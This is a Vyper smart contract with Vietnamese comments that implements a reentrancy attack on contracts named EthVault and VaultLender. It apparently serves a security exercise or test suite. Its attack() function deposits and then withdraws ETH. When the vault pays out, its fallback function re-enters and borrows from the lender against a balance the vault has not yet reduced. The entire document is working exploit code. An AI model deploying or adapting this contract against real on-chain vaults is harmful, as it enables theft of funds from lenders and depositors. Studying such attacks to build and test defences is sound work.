# pragma version 0.4.3
"""
@title ReentrancyAttacker: contract tấn công cặp reentrancy/EthVault (EthVault + VaultLender)
@notice Khi vault gửi ETH bằng raw_call với dữ liệu rỗng, hàm __default__ của contract này chạy.
        Lúc đó vault CHƯA trừ số dư → gọi lender.borrow để vay bằng số dư cũ.
"""

interface IEthVault:
    def deposit(): payable
    def withdraw(_amount: uint256): nonpayable

interface IVaultLender:
    def borrow(_amount: uint256): nonpayable

vault: IEthVault
lender: IVaultLender
amount: uint256          # số ETH đã gửi (để tính số USDC sẽ vay trong __default__)
borrowed: bool


@deploy
def __init__(_vault: IEthVault, _lender: IVaultLender):
    self.vault = _vault
    self.lender = _lender


@external
@payable
def attack():
    """Gửi msg.value vào vault, rồi rút toàn bộ ngay."""
    self.amount = msg.value
    extcall self.vault.deposit(value=msg.value)
    extcall self.vault.withdraw(msg.value)


@external
@payable
def __default__():
    """Nhận ETH từ vault: vay tối đa dựa trên số dư CŨ (amount * 2000 * 50%)."""
    if msg.sender == self.vault.address and not self.borrowed:
        self.borrowed = True
        extcall self.lender.borrow(self.amount * 2000 * 5000 // 10000)
